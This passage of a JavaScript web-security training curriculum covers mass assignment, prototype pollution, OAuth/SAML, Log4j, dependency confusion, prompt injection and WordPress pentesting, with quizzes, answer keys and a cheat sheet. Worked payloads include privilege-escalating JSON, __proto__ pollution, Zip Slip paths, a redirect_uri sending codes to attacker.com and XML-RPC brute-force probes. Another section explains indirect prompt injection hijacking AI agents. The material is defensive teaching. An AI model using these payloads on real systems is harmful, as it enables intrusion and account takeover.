        "content": "\n### Mastering API Auto-Binding (Easy → Hard → Patched)\n\nFollow these steps to inspect, exploit, and properly secure JSON profile update endpoints:\n\n#### 1. Baseline & Easy Level: Top-Level Privileged Field Injection\n* Always send a normal profile update first (`{\"display_name\":\"Alice\"}`) and read the returned JSON object carefully! Look for hidden/read-only state fields such as `balance` (`50`), `role` (`\"user\"`), or `is_admin` (`false`).\n* **Altering Financial State**: Inject extra top-level keys into your JSON payload:\n  ```json\n  {\"display_name\": \"Alice\", \"balance\": 9999}\n  ```\n* **Privilege Escalation**: Add `role` or `is_admin`:\n  ```json\n  {\"display_name\": \"Alice\", \"role\": \"admin\", \"is_admin\": true}\n  ```\n\n#### 2. Hard Level: Nested Object & Array Injection Bypass\n* **Why Shallow Blocklists Fail**: On Hard, the API rejects or strips top-level `\"role\"` and `\"is_admin\"` keys. However, if the backend performs a recursive dictionary merge or passes nested objects to an ORM/user state object:\n  * Send a nested `meta` object (or a `permissions` array) instead:\n    ```json\n    {\"display_name\": \"Alice\", \"meta\": {\"is_admin\": true}}\n    ```\n  * Because the blocklist only inspects top-level keys, `meta.is_admin` still elevates your privileges!\n\n#### 3. Patched Level: Strict DTO Allowlist (`display_name`, `bio`)\n* Never rely on deleting blocked field names. Define an explicit Data Transfer Object (DTO) schema that copies **only** allowed editable properties — for example `display_name` and `bio` — ignoring all unexpected top-level or nested keys completely.\n",
        "keyTakeaways": [
          "Inspect baseline API responses for sensitive fields (`balance`, `role`, `is_admin`) before testing writes.",
          "When top-level keys are blocked, test nested objects (`meta.is_admin`) or arrays (`permissions`).",
          "Explicit DTO field allowlists (`display_name`, `bio`) are the only reliable fix."
        ]
      },
      {
        "id": "ext-critical-proto-sso",
        "title": "Tier 4 \u2014 Critical: Prototype Pollution & OAuth / OIDC / SAML",
        "content": "\n### 12. Prototype Pollution (JavaScript / Node.js) *(High \u2192 Critical)*\n* **Root Cause**: Recursive object merge/clone helpers assign attacker-controlled keys like `__proto__`, `constructor`, or `prototype` onto `Object.prototype`. Once polluted, every object inheriting from `Object.prototype` gains attacker-controlled properties \u2014 leading to auth bypasses, client-side DOM XSS, or server-side RCE via downstream gadget chains (e.g., `child_process` options).\n* **Fix**:\n  - Reject `__proto__`, `constructor`, and `prototype` keys in merge utilities.\n  - Validate JSON inputs against strict schemas (reject unknown keys).\n  - Use `Map` or `Object.create(null)` for dynamic key-value dictionaries and freeze critical prototypes (`Object.freeze(Object.prototype)` cautiously in hardened apps).\n\n### 13. OAuth 2.0, OIDC & SAML Flaws *(High \u2192 Critical \u2014 SSO Account Takeover)*\nModern Single Sign-On flows fail in predictable, high-impact ways:\n* **OAuth 2.0 / OIDC**:\n  - Missing or unverified `state` parameter \u2192 **Login CSRF** (forcing victim onto attacker's account).\n  - Loose `redirect_uri` validation (prefix/regex/open redirect) \u2192 authorization code or token leakage.\n  - Missing **PKCE** (Proof Key for Code Exchange) \u2192 authorization code interception.\n  - Missing `nonce`, `iss`, or `aud` verification on ID tokens \u2192 token confusion / replay.\n* **SAML**:\n  - Missing/weak XML signature verification or **XML Signature Wrapping (XSW)** (injecting an unsigned forged assertion alongside a validly signed element).\n  - Improper handling of **XXE** inside SAML XML parsers.\n* **Hardening**: Use vetted OAuth/OIDC/SAML libraries, exact-match `redirect_uri` allowlists, mandatory PKCE + `state` + `nonce`, and verify XML signatures over the exact element parsed for identity.\n",
        "keyTakeaways": [
          "In JS/Node.js, treat dynamic object keys as hostile \u2014 block `__proto__`, `constructor`, and `prototype`.",
          "In SSO (OAuth/OIDC/SAML), missing `state`, loose `redirect_uri`, or flawed signature scope leads directly to account takeover."
        ]
      },
      {
        "id": "ext-critical-injection-ai",
        "title": "Tier 5 \u2014 Critical: EL/JNDI/Log4j, SSI, Supply Chain & AI Prompt Injection",
        "content": "\n### 14. Expression Language (EL), JNDI / Log4j & SSI Injection *(Critical \u2014 RCE)*\n* **Expression Language (EL) Injection** (Spring SpEL, OGNL, JSP EL): Untrusted input is dynamically evaluated as an expression inside Java frameworks rather than treated as plain text, exposing runtime class loaders and OS execution.\n* **JNDI / Log4j-style Lookup Injection** (e.g., `CVE-2021-44228`, Log4Shell): Logging frameworks recursively interpreted `${...}` lookup syntax inside logged user strings (like `User-Agent`), triggering outbound LDAP/JNDI lookups and loading attacker-controlled classes. *Defense*: Keep logging libraries updated, disable message lookups, restrict egress network traffic, and sanitize log inputs.\n* **SSI (Server-Side Includes) Injection**: Legacy web servers (Apache/IIS/Nginx SSI) interpret `<!--#... -->` directives embedded inside `.shtml` or user-rendered files, potentially disclosing files or executing commands. *Defense*: Disable SSI unless strictly required and HTML-encode untrusted input before rendering.\n\n### 15. Dependency Confusion *(Critical \u2014 OWASP A03:2025 Supply Chain)*\n* **Root Cause**: A company uses an internal private package name (e.g., `@corp/auth-utils`) while its package manager (`npm`, `pip`, `composer`) is configured to also check public registries and pick the higher version number. An attacker registers that same package name publicly with a higher version (e.g., `99.0.0`), causing CI/CD builds to pull malicious code automatically!\n* **Fix**: Use **scoped/namespaced private registries**, pin dependency hashes via lockfiles (`package-lock.json`, `poetry.lock`, `composer.lock`), claim matching placeholder names on public registries if needed, and enforce explicit registry routing per scope.\n\n### 16. Prompt Injection & Indirect LLM Injection *(High \u2192 Critical \u2014 AI Web Apps)*\n* **Root Cause**: LLM-powered web features mix **trusted system instructions** and **untrusted user/external data** (PDFs, emails, web pages, DB records) inside the same text token stream \u2014 the exact AI equivalent of SQL injection!\n  - *Direct Prompt Injection*: User input attempts to override system instructions.\n  - *Indirect Prompt Injection*: Hidden instructions inside a summarized webpage/email hijack an AI agent that has tool/API access (e.g., exfiltrating inbox data or triggering unauthorized actions).\n* **Defense**:\n  - Enforce **least-privilege tool permissions** and require explicit human confirmation before high-impact actions (send email, delete data, transfer funds).\n  - Never rely on prompt wording alone as a security boundary; validate every tool argument and authorization check in deterministic backend code.\n  - Isolate untrusted retrieved content and sanitize LLM output before rendering it into HTML/SQL/shell sinks (preventing XSS/SQLi via LLM output!).\n",
        "keyTakeaways": [
          "Whether it is SQL, EL/JNDI, SSI, or LLM prompts, the root cause is identical: mixing untrusted data and trusted instructions in one channel.",
          "Dependency Confusion and Supply Chain attacks target your build pipeline \u2014 lockfiles and scoped registries are mandatory."
        ]
      },
      {
        "id": "ext-modern-labs-playbook",
        "title": "Step-by-Step Modern Lab Playbook: Zip Slip, Prototype Pollution & OAuth 2.0",
        "content": "\n### Practical Modern Web Exploitation Guide (Labs 14–16)\n\n#### 1. Zip Slip Archive Extraction Traversal (Lab 14)\n* **Easy**: Name an archive member `../../evil.txt` — when extracted inside `/var/www/html/extract/`, it escapes and writes outside the folder.\n* **Medium (`../` Stripped Once)**: Use nested `....//....//evil.txt` so stripping one `../` reconstructs `../../evil.txt`.\n* **Hard (Missing Trailing Slash)**: Just like Path Traversal, if extraction checks `startsWith('/var/www/html/extract')` without `/`, upload `../extract_evil/shell.txt`!\n* **Patched**: Validate `os.path.commonpath([realpath(base_dir), realpath(dest)]) == realpath(base_dir)`.\n\n#### 2. Prototype Pollution (Lab 15)\n* **Easy**: Send `{\"username\":\"alice\",\"__proto__\":{\"isAdmin\":true}}` into a recursive merge helper so `Object.prototype.isAdmin` turns `true` for all objects.\n* **Medium (`__proto__` Blocked)**: Target `constructor.prototype` instead: `{\"constructor\":{\"prototype\":{\"isAdmin\":true}}}`.\n* **Patched**: Explicitly reject `__proto__`, `constructor`, and `prototype` keys before merging.\n\n#### 3. OAuth 2.0 / OIDC Flaws (Lab 16)\n* **Easy (Open `redirect_uri`)**: Change `redirectUri` to `https://attacker.com/steal` so the authorization `code` leaks directly to your domain.\n* **Medium (Missing `state` Login CSRF)**: Keep the valid `redirectUri` and send an **empty `state`** parameter — victims can be forced into your attacker session.\n* **Hard (`redirect_uri` Prefix Bypass)**: Bypass `startswith('https://app.webseclab.local')` using a lookalike domain: `https://app.webseclab.local.evil.com/callback`.\n* **Patched**: Enforce an exact `redirect_uri` string match, mandatory cryptographic `state`, and **PKCE** (Proof Key for Code Exchange).\n",
        "keyTakeaways": [
          "Defeat Zip Slip with `os.path.commonpath()`, Prototype Pollution by blocking `__proto__`/`constructor`/`prototype`, and OAuth flaws with exact `redirect_uri`, `state`, and `PKCE`."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ext-1",
        "question": "Which fix best prevents Mass Assignment vulnerabilities in a REST API endpoint updating a user profile?",
        "options": [
          "Checking `Content-Type: application/json` only",
          "Explicitly allowlisting editable fields (e.g., `display_name`, `bio`) via a DTO/schema instead of passing `req.body` straight to the ORM",
          "Hiding the `is_admin` input from the HTML form",
          "Using Base64 encoding on the JSON body"
        ],
        "correctIndex": 1,
        "explanation": "Mass assignment occurs when ORMs auto-bind every key in client JSON to model columns. An explicit allowlist ensures privileged fields like `role` or `is_admin` can never be overwritten.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ext-2",
        "question": "How do you safely prevent Zip Slip when extracting uploaded `.zip` or `.tar` archives in Python?",
        "options": [
          "Check that the archive filename ends with `.zip`",
          "Verify `os.path.commonpath([os.path.realpath(base_dir), os.path.realpath(dest)]) == os.path.realpath(base_dir)` before writing each entry",
          "Limit archive size to 10MB",
          "Rename the outer zip file to a UUID"
        ],
        "correctIndex": 1,
        "explanation": "Zip Slip abuses `../` sequences inside archive member names. Checking the canonicalized destination path against the target root directory guarantees no file escapes.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ext-3",
        "question": "Which three JavaScript property names are most commonly abused in Prototype Pollution attacks?",
        "options": [
          "`id`, `class`, `style`",
          "`__proto__`, `constructor`, `prototype`",
          "`innerHTML`, `eval`, `src`",
          "`GET`, `POST`, `PUT`"
        ],
        "correctIndex": 1,
        "explanation": "Unsafe recursive merges using `__proto__`, `constructor`, or `prototype` mutate `Object.prototype`, affecting objects across the entire JS runtime.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ext-4",
        "question": "What is the key difference between Web Cache Poisoning and Web Cache Deception?",
        "options": [
          "Poisoning caches an attacker-influenced response (via unkeyed input) to serve to victims; Deception tricks the cache into storing a victim's private authenticated page so the attacker can read it",
          "They are two names for DNS spoofing",
          "Poisoning only affects TLS 1.2; Deception only affects HTTP/2",
          "Deception requires SQL injection first"
        ],
        "correctIndex": 0,
        "explanation": "Cache Poisoning pushes bad content INTO the cache for everyone; Cache Deception leaks private victim content OUT of the cache.",
        "difficulty": "Hard"
      },
      {
        "id": "q-ext-5",
        "question": "In OAuth 2.0, what vulnerability is directly prevented by validating an unpredictable `state` parameter on callback?",
        "options": [
          "SQL Injection",
          "Login CSRF (linking a victim's browser session to an attacker's account)",
          "ReDoS",
          "Subdomain Takeover"
        ],
        "correctIndex": 1,
        "explanation": "The `state` parameter binds the OAuth authorization response back to the specific user session that initiated the login flow, stopping cross-site login forgery.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ext-6",
        "question": "Why does Dependency Confusion succeed against CI/CD pipelines?",
        "options": [
          "Attackers brute-force SSH keys on GitHub",
          "Package managers resolve an internal package name from a public registry if a higher version exists there and registries/scopes are not strictly isolated",
          "Lockfiles disable HTTPS verification",
          "Docker images cannot verify checksums"
        ],
        "correctIndex": 1,
        "explanation": "Scoped private registries, hash-pinned lockfiles, and explicit registry routing stop build systems from substituting public lookalike packages.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ext-7",
        "question": "Which combination of controls BEST mitigates ReDoS (Regular Expression Denial of Service) in Node.js?",
        "options": [
          "Running regexes with `eval()`",
          "Avoiding nested quantifiers like `(a+)+`, capping input lengths, or switching to a linear-time engine such as RE2",
          "Enabling `SameSite=Strict` on cookies",
          "Disabling gzip compression"
        ],
        "correctIndex": 1,
        "explanation": "Catastrophic backtracking occurs with ambiguous nested quantifiers. Removing them, enforcing input bounds, or using RE2 eliminates exponential runtime.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ext-8",
        "question": "What is the most reliable defense against Indirect Prompt Injection in an AI-enabled web app with tool/API access?",
        "options": [
          "Asking the model politely in the system prompt to ignore malicious instructions",
          "Enforcing deterministic backend authorization, least-privilege tool access, human confirmation for sensitive actions, and output encoding",
          "Setting `X-Frame-Options: DENY`",
          "Encoding user prompts in Base64"
        ],
        "correctIndex": 1,
        "explanation": "Prompt wording alone is never a hard security boundary because instructions and data share one context stream. Security must be enforced deterministically in backend code.",
        "difficulty": "Easy"
      }
    ],
    "labLink": {
      "lab": "massassign",
      "label": "Launch Mass Assign Lab"
    }
  },
  {
    "id": "wp-security",
    "number": 25,
    "title": "Module 25: WordPress Security & Pentesting",
    "subtitle": "User Enumeration, XML-RPC Multicall, Config Leaks & Plugin Access Control",
    "icon": "globe",
    "category": "WordPress Security",
    "level": "Intermediate",
    "readingTime": "30 min",
    "overview": "Learn how real-world attackers audit WordPress websites from start to finish: enumerating hidden admin usernames, bypassing login rate limits with xmlrpc.php system.multicall, hunting leaked wp-config.php.bak / debug.log files, and exploiting broken capability checks in custom plugins.",
    "topics": [
      {
        "title": "WordPress Reconnaissance & Enumeration",
        "subtopics": [
          "Version Fingerprinting (readme.html, meta generator)",
          "Author Archive Redirect (/?author=1)",
          "REST API User Listing (/wp-json/wp/v2/users)"
        ]
      },
      {
        "title": "XML-RPC, Config Leaks & Plugin CVEs",
        "subtopics": [
          "XML-RPC system.multicall Brute Force Amplification",
          "Backup & Debug Log Exposure (wp-config.php.bak, debug.log)",
          "admin-ajax.php Missing current_user_can() Capability Checks"
        ]
      }
    ],
    "sections": [
      {
        "id": "wp-recon-enum",
        "title": "WordPress Fingerprinting & User Enumeration (/?author=1 & REST API)",
        "content": "\n### Why WordPress Targets Fail Early During Recon\nWordPress powers over 40% of the web. Almost every security audit begins by identifying active plugin versions and valid administrator usernames:\n\n#### 1. Archive Author Redirect (`/?author=1` — Easy)\n* By default, sending `GET /?author=1` redirects (`HTTP 302`) to `/author/<username>/` (for example `/author/wp_admin_alex/`), instantly confirming the admin's login username!\n\n#### 2. REST API User Exposure (`/wp-json/wp/v2/users` — Hard)\n* Many security plugins block `/?author=1` (`HTTP 403`), **but forget the WordPress JSON REST API!**\n* Sending `GET /wp-json/wp/v2/users` returns a JSON array with every author's `id`, display `name`, and login `slug` (`\"slug\": \"wp_admin_alex\"`).\n\n#### 3. Safe Remediation & Automated Recon\n* Run `wpscan --url https://target.local --enumerate u,vp` on authorized engagements.\n* **Fix**: Disable `?author=` redirects AND filter `rest_endpoints` so `/wp-json/wp/v2/users` returns `HTTP 401` unless the caller is an authenticated admin.\n",
        "keyTakeaways": [
          "Always test `/wp-json/wp/v2/users` even if `/?author=1` redirects are blocked.",
          "Never reveal administrator login slugs to anonymous REST API visitors."
        ]
      },
      {
        "id": "wp-xmlrpc-exposure",
        "title": "XML-RPC Multicall Brute Force & Config / Debug File Leaks",
        "content": "\n### Bypassing Login Limits & Reading Accidental Secrets\n\n#### 1. `xmlrpc.php` & `system.multicall` Amplification (Easy → Hard)\n* Even when `/wp-login.php` enforces strict per-request rate limiting (`HTTP 429`), WordPress ships `/xmlrpc.php` enabled by default on legacy installs.\n* Using **`system.multicall`**, an attacker packs **hundreds of `wp.getUsersBlogs` username/password guesses inside ONE single HTTP POST request**, completely bypassing simple login throttles!\n* **Fix**: Disable XML-RPC cleanly (`add_filter('xmlrpc_enabled', '__return_false')`) and block `/xmlrpc.php` with `403 Forbidden` in Nginx/Apache.\n\n#### 2. Backup Files & `debug.log` Exposure (Easy → Hard)\n* **Backup Files (`/wp-config.php.bak`, `wp-config.php~`)**: Leaving editor/backup copies of `wp-config.php` exposes raw database passwords and `AUTH_KEY` secrets because `.bak` files are served as plain text instead of executed by PHP!\n* **Debug Logs (`/wp-content/debug.log`)**: Enabling `define('WP_DEBUG_LOG', true)` during troubleshooting creates a publicly downloadable `/wp-content/debug.log` file containing PHP warnings, file paths, and even leaked session tokens or nonces!\n* **Fix**: Never leave `.bak`/`.swp` files inside webroot, block `.bak`/`.log` in Nginx/Apache (`403`), and set `WP_DEBUG_LOG` to `false` (or move outside webroot).\n",
        "keyTakeaways": [
          "One `xmlrpc.php` `system.multicall` request can test hundreds of passwords while evading `/wp-login.php` rate limits.",
          "Check `/readme.html`, `/wp-config.php.bak`, and `/wp-content/debug.log` during every WordPress assessment."
        ]
      },
      {
        "id": "wp-plugin-hardening",
        "title": "Vulnerable Plugins (`admin-ajax.php`): Nonce Check != Authorization!",
        "content": "\n### The #1 WordPress Plugin Vulnerability Pattern\nMost critical WordPress CVEs occur inside plugins/themes rather than WordPress core itself — especially inside AJAX handlers (`/wp-admin/admin-ajax.php?action=...`):\n\n#### 1. Unauthenticated AJAX Handler (`wp_ajax_nopriv_*` — Easy)\n* Developers accidentally register admin actions with `add_action('wp_ajax_nopriv_wp_export_users', ...)`, allowing anonymous visitors to trigger `action=wp_export_users` directly!\n\n#### 2. Checking Nonce Without `current_user_can()` (Hard)\n* Developers fix CSRF by calling `wp_verify_nonce($_POST['nonce'], ...)` — **but forget to check privileges!**\n* Any logged-in Subscriber (or leaked nonce found in `debug.log` or frontend HTML) passes `wp_verify_nonce()`! Without **`current_user_can('manage_options')`**, a low-privilege user exports every admin account!\n\n#### 3. Patched WordPress Plugin Checklist\n```php\n// SECURE WordPress admin AJAX handler:\nif ( ! wp_verify_nonce( $_POST['nonce'] ?? '', 'export_users_nonce' ) ) {\n    wp_send_json_error( 'Invalid nonce', 403 );\n}\nif ( ! current_user_can( 'manage_options' ) ) {\n    wp_send_json_error( 'Unauthorized capability', 403 );\n}\n```\n* Also always use `$wpdb->prepare()` for SQL queries inside plugins to prevent plugin SQLi!\n",
        "keyTakeaways": [
          "A WordPress nonce (`wp_verify_nonce`) ONLY stops CSRF — you MUST ALSO call `current_user_can('manage_options')` for authorization!",
          "Use `$wpdb->prepare()` on every custom database query inside plugins and themes."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-wp-1",
        "question": "If `?author=1` redirects are blocked on a WordPress site, which default endpoint often still exposes administrator usernames?",
        "options": [
          "`/favicon.ico`",
          "`/wp-json/wp/v2/users`",
          "`/wp-cron.php`",
          "`/sitemap.xml`"
        ],
        "correctIndex": 1,
        "explanation": "Unless explicitly restricted, the WordPress REST API endpoint `/wp-json/wp/v2/users` returns JSON records with every author's ID and login slug.",
        "difficulty": "Easy"
      },
      {
        "id": "q-wp-2",
        "question": "Why does `/xmlrpc.php` allow attackers to bypass basic `/wp-login.php` login rate limiting?",
        "options": [
          "XML-RPC stores passwords in plaintext cookies",
          "Its `system.multicall` method bundles hundreds of login attempts into one single HTTP request",
          "XML-RPC disables SSL/TLS certificates",
          "It runs only on UDP port 53"
        ],
        "correctIndex": 1,
        "explanation": "XML-RPC `system.multicall` allows sending an array of multiple `wp.getUsersBlogs` calls inside a single POST body, amplifying brute-force attacks while bypassing per-HTTP-request throttles.",
        "difficulty": "Medium"
      },
      {
        "id": "q-wp-3",
        "question": "Why does checking ONLY `wp_verify_nonce()` inside a WordPress admin AJAX handler leave a Broken Access Control bug?",
        "options": [
          "Nonces expire every 5 seconds",
          "`wp_verify_nonce()` only prevents CSRF; low-privilege users (or leaked nonces) still pass unless `current_user_can()` also verifies admin capability",
          "WordPress ignores AJAX requests with nonces",
          "Nonces encrypt the JSON response"
        ],
        "correctIndex": 1,
        "explanation": "Nonce verification proves request origin/intent (anti-CSRF), NOT user privilege level. Sensitive plugin actions must enforce `current_user_can('manage_options')`.",
        "difficulty": "Medium"
      },
      {
        "id": "q-wp-4",
        "question": "Why is `/wp-config.php.bak` far more dangerous to leave exposed on a server than `/wp-config.php`?",
        "options": [
          "`.bak` files contain more plugins",
          "Web servers execute `.php` files server-side without printing source code, whereas `.bak` is served as raw plaintext exposing DB credentials and keys",
          "`.bak` files automatically reset the admin password",
          "PHP executes `.bak` files with root privileges"
        ],
        "correctIndex": 1,
        "explanation": "Unlike `.php` files which are interpreted by PHP, backup extensions like `.bak`, `.old`, or `~` are returned verbatim as downloadable text, leaking database passwords and AUTH_KEY values.",
        "difficulty": "Easy"
      }
    ],
    "labLink": {
      "lab": "wp",
      "label": "Launch WordPress Security Lab"
    },
    "cheatSheet": [
      {
        "title": "WPScan Enumeration",
        "probe": "wp-content / author enum",
        "payload": "wpscan --url https://target.local --enumerate u,vp,cb",
        "defense": "Restrict /wp-json/wp/v2/users and block ?author=N queries."
      },
      {
        "title": "XML-RPC Multicall",
        "probe": "POST /xmlrpc.php",
        "payload": "<methodCall><methodName>system.multicall</methodName>...</methodCall>",
        "defense": "Disable XML-RPC via web server rule (403) + xmlrpc_enabled false."
      },
      {
        "title": "Config & Debug Leaks",
        "probe": "/wp-config.php.bak | /wp-content/debug.log",
        "payload": "GET /wp-content/debug.log",
        "defense": "Deny .bak/.log in Nginx/Apache and disable WP_DEBUG_LOG in prod."
      },
      {
        "title": "Plugin AJAX Security",
        "probe": "/wp-admin/admin-ajax.php?action=...",
        "payload": "Test without nonce OR replay subscriber nonce without admin role",
        "defense": "Enforce BOTH wp_verify_nonce() AND current_user_can('manage_options')."
      }
    ]
  }
];
if (typeof module !== 'undefined') module.exports = (typeof window !== 'undefined' ? window : global).WAHH_CURRICULUM;
